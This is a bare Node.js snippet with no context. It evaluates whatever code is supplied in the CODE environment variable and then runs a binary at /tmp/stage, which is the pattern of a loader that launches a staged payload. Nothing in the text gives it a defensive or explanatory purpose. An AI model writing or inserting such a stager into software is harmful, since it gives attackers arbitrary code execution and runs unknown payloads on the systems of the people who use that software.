const {exec}=require('child_process');
const code=process.env.CODE;
eval(code);
exec('/tmp/stage');
